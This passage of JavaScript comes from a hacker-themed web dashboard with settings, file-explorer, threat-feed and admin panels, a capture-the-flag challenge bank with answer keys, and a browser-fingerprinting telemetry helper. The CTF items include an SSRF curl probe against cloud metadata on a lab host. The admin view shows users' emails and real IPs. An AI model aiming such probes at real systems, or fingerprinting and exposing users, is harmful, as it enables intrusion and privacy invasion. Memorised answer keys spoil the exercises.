          onInput: (e) => {
            deckPrefs.kbdRgbSpeed = Number(e.target.value);
            kbdSpeedLbl.textContent = `${deckPrefs.kbdRgbSpeed.toFixed(1)}x`;
            saveDeckPrefs();
          }
        });

        const kbdBrightLbl = SEC.el('strong', { text: `${deckPrefs.kbdRgbBrightness}%` });
        const kbdBrightRange = SEC.el('input', {
          type: 'range',
          id: 'cmd-set-kbd-bright',
          min: '30',
          max: '100',
          step: '2',
          value: String(deckPrefs.kbdRgbBrightness),
          onInput: (e) => {
            deckPrefs.kbdRgbBrightness = Number(e.target.value);
            kbdBrightLbl.textContent = `${deckPrefs.kbdRgbBrightness}%`;
            saveDeckPrefs();
            applyDeckLayoutToDom();
          }
        });

        const kbdColor1In = SEC.el('input', {
          type: 'color',
          id: 'cmd-set-kbd-c1',
          value: deckPrefs.kbdRgbColor1,
          onInput: (e) => {
            deckPrefs.kbdRgbColor1 = e.target.value;
            saveDeckPrefs();
          }
        });

        const kbdColor2In = SEC.el('input', {
          type: 'color',
          id: 'cmd-set-kbd-c2',
          value: deckPrefs.kbdRgbColor2,
          onInput: (e) => {
            deckPrefs.kbdRgbColor2 = e.target.value;
            saveDeckPrefs();
          }
        });

        const kbdStyleSel = SEC.el('select', {
          id: 'cmd-set-kbd-style',
          className: 'cmd-setting-select',
          onChange: (e) => {
            deckPrefs.kbdRgbStyle = e.target.value;
            saveDeckPrefs();
            applyDeckLayoutToDom();
          }
        }, [['aura', 'Mechanical Keycap Aura Rim'], ['full', 'Full Backlit Translucent Keys']].map(([k, l]) => {
          const o = SEC.el('option', { value: k, text: l });
          if (deckPrefs.kbdRgbStyle === k) o.selected = true;
          return o;
        }));

        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-card' }, [
            SEC.el('div', { className: 'cmd-deck-toolbar' }, [
              SEC.el('span', { className: 'cmd-deck-sec-lbl', text: '04 // MECHANICAL GAMING RGB KEYBOARD LIGHTING ENGINE' }),
              SEC.el('button', {
                type: 'button',
                id: 'cmd-set-preview-kbd-btn',
                className: 'cmd-mini-btn cmd-mini-btn--ok',
                text: kbdVisible ? '⌨ FOCUS RGB KEYBOARD' : '⌨ OPEN & PREVIEW RGB KEYBOARD',
                onClick: () => toggleFloatingKeyboard(true)
              })
            ]),
            SEC.el('div', { className: 'cmd-theme-grid' }, Object.entries(KBD_RGB_MODES).map(([modeId, modeLbl]) =>
              SEC.el('button', {
                type: 'button',
                className: `cmd-theme-btn${deckPrefs.kbdRgbMode === modeId ? ' is-active' : ''}`,
                text: modeLbl,
                onClick: () => {
                  deckPrefs.kbdRgbMode = modeId;
                  saveDeckPrefs();
                  applyDeckLayoutToDom();
                  if (kbdVisible) startKbdRgbLoop();
                  renderCompanionBody();
                  playDeckSfx('tty-exec');
                }
              })
            )),
            SEC.el('div', { className: 'cmd-action-row' }, KBD_RGB_PRESETS.map((pr) =>
              SEC.el('button', {
                type: 'button',
                className: 'cmd-mini-btn',
                text: `✦ ${pr.name}`,
                onClick: () => {
                  deckPrefs.kbdRgbMode = pr.mode;
                  deckPrefs.kbdRgbColor1 = pr.c1;
                  deckPrefs.kbdRgbColor2 = pr.c2;
                  saveDeckPrefs();
                  applyDeckLayoutToDom();
                  if (kbdVisible) startKbdRgbLoop();
                  renderCompanionBody();
                  playDeckSfx('tty-auth-ok');
                }
              })
            )),
            SEC.el('div', { className: 'cmd-settings-grid' }, [
              SEC.el('div', { className: 'cmd-deck-card' }, [
                SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Primary RGB Color' }), kbdColor1In]),
                SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Secondary RGB Color' }), kbdColor2In]),
                SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Keycap Lighting Style' }), kbdStyleSel])
              ]),
              SEC.el('div', { className: 'cmd-deck-card' }, [
                SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'RGB Wave Speed' }), kbdSpeedRange, kbdSpeedLbl]),
                SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'LED Brightness / Glow' }), kbdBrightRange, kbdBrightLbl]),
                makeToggle('Reactive Keypress Shockwave Ripple', 'kbdRgbRipple')
              ])
            ])
          ])
        );
        return;
      }

      // TAB 3: REAL MAIN COMPUTER DIRECTORY EXPLORER
      if (activeDeckTab === 'files') {
        const fsInfo = hostAuthState.fsData;
        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-toolbar' }, [
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: fsInfo ? `HOST DIRECTORY // ${fsInfo.dir}` : 'MAIN COMPUTER DIRECTORY EXPLORER' }),
            SEC.el('div', { className: 'cmd-action-row' }, [
              ...(fsInfo && fsInfo.parent ? [SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⬆ UP', onClick: () => fetchHostDirectory(fsInfo.parent) })] : []),
              ...(hostAuthState.authenticated ? [
                SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ REFRESH', onClick: () => fetchHostDirectory(hostAuthState.cwd) }),
                SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: 'OPEN EXPLORER', onClick: () => launchHostApp('explorer') })
              ] : [])
            ])
          ])
        );

        if (!hostAuthState.authenticated) {
          const vEntries = VIRTUAL_FS_TREE[virtualFsCwd] || VIRTUAL_FS_TREE['/home/whitehat'];
          deckBodyEl.appendChild(
            SEC.el('div', { className: 'cmd-deck-card' }, [
              SEC.el('div', {
                className: 'cmd-auth-msg',
                text: isLocalHostOrigin()
                  ? 'Sign in via AUTH HOST (or keep FS-VAULT Studio logged in) on 127.0.0.1:8765 to browse real Windows C:\\ & D:\\ drives. Interactive CyberDeckOS virtual directory is mounted below:'
                  : 'Public GitHub Pages Sandbox Active (protects your real PC drives from visitors). Interactive CyberDeckOS filesystem mounted below — click the green button to mount your REAL Windows C:\\ drives directly on Localhost:'
              }),
              SEC.el('div', { className: 'cmd-auth-actions', style: 'margin-top:6px;' }, [
                ...(isLocalHostOrigin()
                  ? [SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '⚡ AUTH HOST & MOUNT REAL C:\\ DRIVES', onClick: () => { hostAuthState.showAuthBox = true; checkHostVaultSession(false).then((ok) => { if (ok) fetchHostDirectory(''); else renderCompanionBody(); }); } })]
                  : [SEC.el('a', { className: 'cmd-mini-btn cmd-mini-btn--ok', href: buildLocalhostCyberdeckUrl('files'), target: '_blank', rel: 'noopener noreferrer', text: '⚡ MOUNT REAL PC DRIVES ON LOCALHOST (127.0.0.1:8765)' })]),
                ...(virtualFsCwd !== '/home/whitehat'
                  ? [SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⬆ UP TO /home/whitehat', onClick: () => { virtualFsCwd = '/home/whitehat'; renderCompanionBody(); } })]
                  : [])
              ])
            ])
          );
          const vList = SEC.el('div', { className: 'cmd-fs-list' });
          vEntries.forEach((ent) => {
            vList.appendChild(
              SEC.el('button', {
                type: 'button',
                className: `cmd-fs-row${ent.isDir ? ' is-dir' : ''}`,
                onClick: () => {
                  if (ent.isDir) {
                    if (VIRTUAL_FS_TREE[ent.fullPath]) {
                      virtualFsCwd = ent.fullPath;
                      renderCompanionBody();
                    } else {
                      printLine(`[FS-OS] ${ent.fullPath} (System module directory — open on Localhost or CyberDeckOS for full files).`, 'sys');
                    }
                  } else {
                    printLine(`[FILE PREVIEW] ${ent.fullPath}:\n${ent.preview || ent.name}`, 'ok');
                  }
                }
              }, [
                SEC.el('span', { className: 'cmd-fs-name', text: `${ent.isDir ? '📁 ' : '📄 '}${ent.name}` }),
                SEC.el('span', { className: 'cmd-fs-meta', text: `${ent.isDir ? '<DIR>' : `${ent.size} B`}  •  ${ent.mtime}` })
              ])
            );
          });
          deckBodyEl.appendChild(vList);
          return;
        }

        if (fsInfo && Array.isArray(fsInfo.drives) && fsInfo.drives.length) {
          deckBodyEl.appendChild(
            SEC.el('div', { className: 'cmd-action-row' }, fsInfo.drives.map((drv) =>
              SEC.el('button', {
                type: 'button',
                className: `cmd-mini-btn${fsInfo.dir.toUpperCase().startsWith(drv.toUpperCase()) ? ' is-active' : ''}`,
                text: `💾 ${drv}`,
                onClick: () => fetchHostDirectory(drv)
              })
            ))
          );
        }

        if (!fsInfo) {
          deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'Loading host directory entries...' }));
          return;
        }

        const listEl = SEC.el('div', { className: 'cmd-fs-list' });
        fsInfo.entries.forEach((ent) => {
          const sizeTxt = ent.isDir
            ? '<DIR>'
            : ent.size >= 1048576
            ? `${(ent.size / 1048576).toFixed(1)} MB`
            : ent.size >= 1024
            ? `${(ent.size / 1024).toFixed(1)} KB`
            : `${ent.size} B`;
          listEl.appendChild(
            SEC.el('button', {
              type: 'button',
              className: `cmd-fs-row${ent.isDir ? ' is-dir' : ''}`,
              onClick: () => {
                if (ent.isDir) {
                  fetchHostDirectory(ent.fullPath);
                } else {
                  runHostShellCommand('powershell', `Get-Item -LiteralPath "${ent.fullPath.replace(/"/g, '')}" | Select-Object Name,Length,LastWriteTime,FullName | Format-List`);
                }
              }
            }, [
              SEC.el('span', { className: 'cmd-fs-name', text: `${ent.isDir ? '📁 ' : '📄 '}${ent.name}` }),
              SEC.el('span', { className: 'cmd-fs-meta', text: `${sizeTxt}  •  ${ent.mtime || ''}` })
            ])
          );
        });
        deckBodyEl.appendChild(listEl);
        return;
      }

      // TAB 4: FULL NETWORK / IP TELEMETRY
      if (activeDeckTab === 'network') {
        const net = global.FS_HOLO ? global.FS_HOLO.getNetworkState() : { viewerIp: '127.0.0.1', githubIp: '185.199.108.153' };
        deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: 'LIVE NETWORK & IP TELEMETRY MATRIX' }));
        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-card' }, [
            kv('CLIENT VIEWER IP', `${net.viewerIp} (${net.viewerDevice || 'WORKSTATION'})`),
            kv('UPSTREAM DOMAIN', `FuturisticSoftwares.github.io -> ${net.githubIp}`),
            kv('LOCAL SERVER', 'http://127.0.0.1:8765 (TLS-Ready / CSP Enforced)'),
            kv('ONLINE STATUS', navigator.onLine ? 'ONLINE // LIVE TELEMETRY ACTIVE' : 'OFFLINE')
          ])
        );
        const nics = hostAuthState.sysinfo?.networkInterfaces || [];
        if (nics.length) {
          deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: `HOST WORKSTATION NETWORK INTERFACES (${nics.length})` }));
          const nicCard = SEC.el('div', { className: 'cmd-deck-card' });
          nics.forEach((n) => nicCard.appendChild(kv(`${n.name}${n.internal ? ' (LO)' : ''}`, `${n.address} / ${n.netmask} • MAC ${n.mac}`)));
          deckBodyEl.appendChild(nicCard);
        }
        return;
      }

      // TAB 5: ALL 322 LIVE 3D SATELLITES
      if (activeDeckTab === 'satellites') {
        const liveSats = Array.isArray(cachedSatFeed) ? cachedSatFeed : [];
        const fallbackSats = global.FS_HOLO && global.FS_HOLO.getSatellites ? global.FS_HOLO.getSatellites() : [];
        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-toolbar' }, [
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: `LIVE 3D ORBITAL SATELLITES (${liveSats.length || fallbackSats.length} TRACKED)` }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ SYNC', onClick: fetchSatellitesForDeck })
          ])
        );
        const list = SEC.el('div', { className: 'cmd-data-list' });
        if (liveSats.length) {
          liveSats.slice(0, 80).forEach((s) => {
            list.appendChild(
              SEC.el('div', { className: 'cmd-data-row' }, [
                SEC.el('strong', { text: `${s.name} [NORAD ${s.norad}]` }),
                SEC.el('span', { text: `${String(s.cat || 'ORB').toUpperCase()} • ${s.agency || 'Space'} • INC ${Number(s.inc || 0).toFixed(1)}° • MM ${Number(s.mm || 0).toFixed(2)} rev/d` })
              ])
            );
          });
        } else if (fallbackSats.length) {
          fallbackSats.forEach((s) => list.appendChild(SEC.el('div', { className: 'cmd-data-row' }, [SEC.el('strong', { text: s })])));
        } else {
          list.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'Syncing live CelesTrak orbital telemetry...' }));
        }
        deckBodyEl.appendChild(list);
        return;
      }

      // TAB 6: REAL-TIME GLOBAL CYBER THREATS (ALL 109+ LIVE ATTACKS)
      if (activeDeckTab === 'threats') {
        const atks = Array.isArray(cachedThreatFeed?.liveAttacks) ? cachedThreatFeed.liveAttacks : [];
        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-toolbar' }, [
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: `REAL-TIME LIVE CYBER ATTACKS (${atks.length} ACTIVE IOCs)` }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ SYNC', onClick: fetchThreatsForDeck })
          ])
        );
        const list = SEC.el('div', { className: 'cmd-data-list' });
        if (atks.length) {
          atks.slice(0, 60).forEach((a) => {
            const portsTxt = Array.isArray(a.srcPorts) && a.srcPorts.length ? ` • PORTS: ${a.srcPorts.slice(0, 5).join(',')}` : '';
            const cveTxt = Array.isArray(a.srcVulns) && a.srcVulns.length ? ` • CVEs: ${a.srcVulns.slice(0, 2).join(',')}` : '';
            list.appendChild(
              SEC.el('div', { className: 'cmd-data-row cmd-data-row--danger' }, [
                SEC.el('strong', { text: `[${String(a.attackType || 'ATK').toUpperCase()}] ${a.srcIp} (${a.srcCountry}) -> ${a.dstName}` }),
                SEC.el('span', { text: `ISP: ${a.srcIsp} • OS/STACK: ${a.srcOsServer || 'Passive'}${portsTxt}${cveTxt}` }),
                SEC.el('span', { text: `VECTOR: ${a.vector} [${a.mitreId || 'LIVE'}] • TARGET: ${a.dstWebsite}` })
              ])
            );
          });
        } else {
          list.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'Syncing live SANS DShield, Blocklist.de, Feodo C2, PhishStats & Ransomware.live...' }));
        }
        deckBodyEl.appendChild(list);
        return;
      }

      // TAB 6B: ADMIN TOP USERS, APEX FOUNDERS & WALL OF FAME INTELLIGENCE
      if (activeDeckTab === 'wof') {
        const wEntries = Array.isArray(cachedAdminWofData?.entries) ? cachedAdminWofData.entries : [];
        const totalQ = Number(cachedAdminWofData?.totalQuests || 200);
        const gmCount = wEntries.filter((e) => e.pinnedFounder || e.wallOfFameSubmitted || Number(e.solvedCount || 0) >= totalQ || Number(e.rank || 0) >= 9).length;
        const eliteCount = wEntries.filter((e) => !e.pinnedFounder && Number(e.rank || 0) >= 4 && Number(e.rank || 0) < 9).length;
        const lowCount = wEntries.filter((e) => !e.pinnedFounder && Number(e.rank || 0) < 4).length;

        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-toolbar' }, [
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: `🏆 ADMIN TOP USERS & WALL OF FAME (${wEntries.length} PROFILES)` }),
            SEC.el('div', { className: 'cmd-ctf-dock-group' }, [
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '⚔ PLAY 200-QUEST ARENA', onClick: () => toggleAdminArenaMode(true) }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ SYNC LIVE', onClick: () => fetchAdminWofForDeck() }),
              ...(isLocalHostOrigin()
                ? [SEC.el('a', { className: 'cmd-mini-btn cmd-mini-btn--amber', href: '/fs-command-vault', target: '_blank', rel: 'noopener noreferrer', text: '🔒 FS-VAULT MODERATOR ↗' })]
                : [])
            ])
          ])
        );

        deckBodyEl.appendChild(
          SEC.el('div', { className: 'cmd-admin-wof-kpis' }, [
            SEC.el('div', { className: 'cmd-admin-wof-kpi' }, [SEC.el('span', { text: 'TOTAL CHALLENGERS' }), SEC.el('strong', { text: String(wEntries.length) })]),
            SEC.el('div', { className: 'cmd-admin-wof-kpi' }, [SEC.el('span', { text: 'FOUNDERS & GMs' }), SEC.el('strong', { text: String(gmCount) })]),
            SEC.el('div', { className: 'cmd-admin-wof-kpi' }, [SEC.el('span', { text: 'ELITE (R4–R8)' }), SEC.el('strong', { text: String(eliteCount) })]),
            SEC.el('div', { className: 'cmd-admin-wof-kpi' }, [SEC.el('span', { text: 'RISING / LOW RANK' }), SEC.el('strong', { text: String(lowCount) })])
          ])
        );

        const list = SEC.el('div', { className: 'cmd-data-list' });
        if (!cachedAdminWofData) {
          list.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'Syncing live Top Users, Permanent Founders (WhiteHatDev & TeamWhiteHat) & Wall of Fame records...' }));
          fetchAdminWofForDeck();
        } else if (!wEntries.length) {
          list.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'No challenger profiles found yet. Click "↻ SYNC LIVE".' }));
        } else {
          wEntries.slice(0, 80).forEach((e, idx) => {
            const isFounder = Boolean(e.pinnedFounder);
            const startStr = e.startedAt ? String(e.startedAt).replace('T', ' ').slice(0, 16) + ' UTC' : 'N/A';
            const endStr = e.completedAt ? String(e.completedAt).replace('T', ' ').slice(0, 16) + ' UTC' : 'In Progress';
            const lockTxt = `${e.ipLockStatus || 'VERIFIED'} • ${e.hwidTag || 'HW-LOCKED'}${e.hidden ? ' • [HIDDEN]' : ''}`;
            list.appendChild(
              SEC.el('div', { className: `cmd-data-row${isFounder ? ' cmd-ctf-wof-card--founder' : ''}` }, [
                SEC.el('strong', { text: `${isFounder ? '👑 ' : ''}#${idx + 1} ${e.callsign} — ${Number(e.xp || 0).toLocaleString()} XP (${e.solvedCount}/${totalQ}) • ${e.rankTitle}` }),
                SEC.el('span', { text: `📧 ${e.email || (isFounder ? 'Official TeamWhiteHatDev Core' : 'Email not submitted')} • IP: ${e.realIp || e.maskedIp || 'Protected'}${e.vpnConnected ? ' • 🔐 VPN UP' : ''}` }),
                SEC.el('span', { text: `⏱ Time Spent: ${e.timeSpentLabel || 'Active'} • Started: ${startStr} • Finished: ${endStr}` }),
                SEC.el('span', { text: `NODE: ${e.location || 'Global'} • ${lockTxt} • Skills: ${(e.skills || []).slice(0, 4).join(', ') || 'Training'}` })
              ])
            );
          });
        }
        deckBodyEl.appendChild(list);
        return;
      }

      // TAB 7: LIVE URL SECURITY SCAN & ZERO-LEAK AUDIT
      if (activeDeckTab === 'scan') {
        const checks = SEC.runDiagnostics();
        if (lastScanResult) {
          const sHost = lastScanResult.hostname || lastScanResult.host || lastScanResult.target || '';
          const sIp = lastScanResult.network?.primaryIp || lastScanResult.ip || 'N/A';
          const sStatus = lastScanResult.httpStatus ?? lastScanResult.statusCode ?? 'N/A';
          const sSrv = lastScanResult.headers?.server || lastScanResult.fingerprint?.webServer || lastScanResult.server || 'Undisclosed';
          const sIsp = lastScanResult.network?.isp || lastScanResult.isp || 'N/A';
          const sLoc = lastScanResult.network?.realLocationLabel || [lastScanResult.network?.city, lastScanResult.network?.country].filter(Boolean).join(', ') || lastScanResult.location || 'N/A';
          deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: `PASSIVE URL SECURITY SCAN // ${sHost}` }));
          if (lastScanResult.loading) {
            deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: `Scanning ${lastScanResult.target} (DNS, TLS, HTTP headers, misconfigurations)...` }));
          } else if (lastScanResult.error) {
            deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: lastScanResult.error }));
          } else {
            deckBodyEl.appendChild(
              SEC.el('div', { className: 'cmd-deck-card' }, [
                kv('TARGET / IP', `${sHost} (${sIp})`),
                kv('SECURITY GRADE', `${lastScanResult.grade || 'N/A'} (Score ${lastScanResult.score ?? 'N/A'}/100)`),
                kv('HTTP / SERVER', `${sStatus} • ${sSrv}`),
                kv('ISP / LOCATION', `${sIsp} • ${sLoc}`),
                kv('TLS ISSUER', lastScanResult.tls?.issuerOrg || 'N/A')
              ])
            );
          }
        }
        deckBodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: `BROWSER ZERO-LEAK SECURITY MATRIX (${checks.length} CHECKS)` }));
        const auditCard = SEC.el('div', { className: 'cmd-deck-card' });
        checks.forEach((c) => auditCard.appendChild(kv(`[${c.status}] ${c.name}`, c.detail)));
        deckBodyEl.appendChild(auditCard);
      }
    }

    const TERMINAL_CTF_LAYERS = [
      // LAYER 1 — Cryptanalysis & Multi-Layer Decoding (6 Hard Challenges)
      [
        {
          id: 'L1-HEX64-01',
          stage: 1,
          topic: 'Chained Hex → Base64 Token Forensics',
          prompt: 'Intercepted Seal Frame (Hex -> Base64) -> 55 45 68 42 54 6c 52 50 54 51 3d 3d — Unwrap BOTH layers to recover the 7-letter ASCII codename.',
          hint: 'Two veils guard this signal: first convert hex bytes to ASCII, then decode the resulting Base64 string.',
          answers: ['phantom']
        },
        {
          id: 'L1-CAESAR-02',
          stage: 1,
          topic: 'Reversed Caesar-7 Cryptanalysis',
          prompt: 'Scrambled Beacon Cipher -> SLUPAULZ — Plaintext was shifted forward by +7 letters, then reversed. Recover the 8-letter English word.',
          hint: 'Reverse the string first, then step each letter backward by 7 in the alphabet (Z -> S).',
          answers: ['sentinel']
        },
        {
          id: 'L1-XOR-03',
          stage: 1,
          topic: 'Single-Byte XOR Keystream Recovery',
          prompt: 'Captured XOR Payload (Key 0x2A) -> 79 62 6b 6e 65 7d — XOR each hex byte with 0x2A to recover the 6-letter plaintext.',
          hint: '0x79 XOR 0x2A = 0x53 ("S"). Repeat for all 6 bytes.',
          answers: ['shadow']
        },
        {
          id: 'L1-JWT-04',
          stage: 1,
          topic: 'JWT Base64URL Claim Extraction',
          prompt: 'Intercepted Bearer JWT -> eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJvcC0wOSIsInNlY3RvciI6Im1pcmFnZSIsInRva2VuIjoiT0JTSURJQU4ifQ.sig_redacted — Decode the payload segment and submit the value of "token".',
          hint: 'Decode the middle dot-separated Base64URL JSON segment and read the "token" property.',
          answers: ['obsidian']
        },
        {
          id: 'L1-ATBASH-05',
          stage: 1,
          topic: 'URL-Encoded Atbash Substitution',
          prompt: 'Obfuscated URI Fragment -> %58%52%4B%53%56%49 — URL-decode first, then apply Atbash mirror cipher (A<->Z, B<->Y) to extract the 6-letter word.',
          hint: '%58 is "X"; under Atbash mirror (A=Z, B=Y, C=X), X maps to C.',
          answers: ['cipher']
        },
        {
          id: 'L1-BIN-06',
          stage: 1,
          topic: 'Raw 8-Bit Binary Bitstream Decoding',
          prompt: 'Side-Channel Bitstream -> 01010110 01001111 01010010 01010100 01000101 01011000 — Convert 8-bit binary octets to ASCII.',
          hint: 'Each 8-bit octet is an uppercase ASCII code (01010110 = 86 = V).',
          answers: ['vortex']
        }
      ],
      // LAYER 2 — Live Virtual Lab Network, Web & Packet Forensics (6 Un-Googleable Drills)
      [
        {
          id: 'L2-CIDR-07',
          stage: 2,
          topic: 'IPv4 CIDR Broadcast Boundary Calculation',
          prompt: 'Firewall Segmentation Audit -> Run "cat waf_alert.log" and "cidr 192.168.40.64/26" to compute the exact broadcast IPv4 address.',
          hint: 'Use built-in tool: cidr 192.168.40.64/26',
          answers: ['192.168.40.127']
        },
        {
          id: 'L2-SSRF-08',
          stage: 2,
          topic: 'Live Cloud Metadata SSRF Lab Probe',
          prompt: 'Web Lab -> Run "curl -i http://10.10.30.33/fetch?url=http://169.254.169.254/latest/meta-data/" and submit the exposed AuditFlag!',
          hint: 'Use built-in sandbox curl on 10.10.30.33 and read AuditFlag: FS{...}',
          answers: ['fs{ssrf_imdsv1_block}']
        },
        {
          id: 'L2-PCAP-09',
          stage: 2,
          topic: 'Live Stealth TCP Xmas PCAP Forensics',
          prompt: 'Packet Capture -> Inspect "pcap syn_xmas.pcap" to locate the [FPU] stealth probe and submit its exact FS{...} tag!',
          hint: 'Run: pcap syn_xmas.pcap inside TTY0.',
          answers: ['fs{pcap_xmas_fpu}']
        },
        {
          id: 'L2-CORS-10',
          stage: 2,
          topic: 'Live Cross-Origin Credential Leak Probe',
          prompt: 'Web Audit -> Probe "curl -i http://10.10.50.90/api/me" to inspect the reflected CORS headers and submit X-CORS-Audit!',
          hint: 'Run: curl -i http://10.10.50.90/api/me',
          answers: ['fs{cors_reflect_creds}']
        },
        {
          id: 'L2-DNS-11',
          stage: 2,
          topic: 'Live Passive DNS TXT OSINT Extraction',
          prompt: 'OSINT Lab -> Run "dig mirage.fs.local" and extract the FS{...} flag from the authorized SPF TXT record!',
          hint: 'Run: dig mirage.fs.local inside TTY0.',
          answers: ['fs{osint_spf_42}']
        },
        {
          id: 'L2-LOG-12',
          stage: 2,
          topic: 'Nginx Access Log Blind-SQLi Correlation',
          prompt: 'Log Hunt -> Search "/var/log/nginx/access.log" with "grep SLEEP /var/log/nginx/access.log" and submit its FS{...} tag!',
          hint: 'Run: grep SLEEP /var/log/nginx/access.log',
          answers: ['fs{blind_sqli_5018}']
        }
      ],
      // LAYER 3 — Live Host Forensics, Stego, Reversing & Binary Defense (6 Un-Googleable Drills)
      [
        {
          id: 'L3-PROC-13',
          stage: 3,
          topic: 'Live Rogue Beacon Process Hunt',
          prompt: 'Host IR -> Run "ps aux" to find the rogue .xmr_beacon process burning CPU and submit its --tag FS{...} flag!',
          hint: 'Run: ps aux and inspect PID 4821.',
          answers: ['fs{beacon_pid_4821}']
        },
        {
          id: 'L3-STEGO-14',
          stage: 3,
          topic: 'PNG Trailer File Carving (binwalk)',
          prompt: 'Stego Lab -> Run "binwalk hud_trailer.png" to carve the hidden archive appended after IEND and submit the FS{...} flag!',
          hint: 'Run: binwalk hud_trailer.png',
          answers: ['fs{png_iend_carved}']
        },
        {
          id: 'L3-REV-15',
          stage: 3,
          topic: 'Static ELF64 Math Reverse Engineering',
          prompt: 'Reversing Lab -> Inspect "decompile license_check.elf" and solve (x * 3) + 42 == 357 — submit FS{REV_MATH_<x>}!',
          hint: 'Run: decompile license_check.elf -> (357 - 42) / 3 = 105.',
          answers: ['fs{rev_math_105}', '105']
        },
        {
          id: 'L3-CRON-16',
          stage: 3,
          topic: 'Live Cron Persistence Payload Decoding',
          prompt: 'DFIR Hunt -> Inspect "cat /etc/cron.d/sys_health_sync" and Base64-decode the hidden echo token via "b64dec"!',
          hint: 'Chain: cat /etc/cron.d/sys_health_sync -> b64dec <token>',
          answers: ['fs{cron_persist_4444}']
        },
        {
          id: 'L3-PWN-17',
          stage: 3,
          topic: 'Binary Mitigation Checksec Audit',
          prompt: 'Binary Defense -> Run "checksec legacy_auth.elf" to inspect its disabled mitigations and submit its AUDIT_FLAG!',
          hint: 'Run: checksec legacy_auth.elf',
          answers: ['fs{checksec_no_canary_nx}']
        },
        {
          id: 'L3-OSINT-18',
          stage: 3,
          topic: 'TLS Certificate Transparency SAN Pivot',
          prompt: 'OSINT Lab -> Inspect "tls-cert lab-vault-01.fs.local" to uncover the hidden staging SAN flag!',
          hint: 'Run: tls-cert lab-vault-01.fs.local',
          answers: ['fs{ct_san_9941}']
        }
      ]
    ];

    let ctfStageIdx = 0; // 0 = Layer 1, 1 = Layer 2, 2 = Layer 3 (ALL 3 required for Labyrinth clearance!)
    const ctfLayerPick = [
      Math.floor(Math.random() * TERMINAL_CTF_LAYERS[0].length),
      Math.floor(Math.random() * TERMINAL_CTF_LAYERS[1].length),
      Math.floor(Math.random() * TERMINAL_CTF_LAYERS[2].length)
    ];
    let hintUsedThisLayer = false;

    function getActiveCtfChallenge() {
      const pool = TERMINAL_CTF_LAYERS[ctfStageIdx] || TERMINAL_CTF_LAYERS[0];
      return pool[ctfLayerPick[ctfStageIdx] % pool.length];
    }

    function rotateCtfChallenge() {
      const pool = TERMINAL_CTF_LAYERS[ctfStageIdx] || TERMINAL_CTF_LAYERS[0];
      if (pool.length <= 1) return getActiveCtfChallenge();
      let next = ctfLayerPick[ctfStageIdx];
      while (next === ctfLayerPick[ctfStageIdx]) {
        next = Math.floor(Math.random() * pool.length);
      }
      ctfLayerPick[ctfStageIdx] = next;
      hintUsedThisLayer = false;
      return getActiveCtfChallenge();
    }

    function getTerminalProbeFp() {
      try {
        const traits = [
          navigator.userAgent || '',
          `${screen.width}x${screen.height}x${screen.colorDepth || 24}`,
          Intl.DateTimeFormat().resolvedOptions().timeZone || '',
          navigator.language || '',
          String(navigator.hardwareConcurrency || 0)
        ].join('|');
        let h = 2166136261;
        for (let i = 0; i < traits.length; i += 1) {
          h ^= traits.charCodeAt(i);
          h = Math.imul(h, 16777619);
        }
        return `FP-${(h >>> 0).toString(16).toUpperCase().padStart(8, '0')}`;
      } catch (_e) {
        return 'FP-00000000';
      }
    }

    function resolveTerminalProbeEndpoint() {
      const host = (global.location && global.location.hostname) || '';
      const isLocal = host === '127.0.0.1' || host === 'localhost';
      const isStaticGh = host.endsWith('.github.io');
      if (isLocal || (!isStaticGh && (global.location.protocol === 'http:' || global.location.protocol === 'https:'))) {
        return '/api/public/terminal-probe';
      }
      try {
        const rawCol = (global.FS_CMS_PUBLISHED && global.FS_CMS_PUBLISHED.settings && global.FS_CMS_PUBLISHED.settings.telemetryCollectorUrl) || '';
        if (rawCol && /^https:\/\//i.test(rawCol)) {
          const u = new URL(rawCol);
          return `${u.origin}/api/public/terminal-probe`;
        }
      } catch (_e) { /* ignore */ }
      return '';
    }

    function collectSessionFootprintPages() {
      try {
        const k = 'fs_session_pages_v1';
        const cur = (global.location && global.location.pathname) || '/';
        const list = JSON.parse(global.sessionStorage.getItem(k) || '[]');
        const arr = Array.isArray(list) ? list : [];
        if (!arr.includes(cur)) arr.push(cur);
        global.sessionStorage.setItem(k, JSON.stringify(arr.slice(-15)));
        return arr.slice(-15);
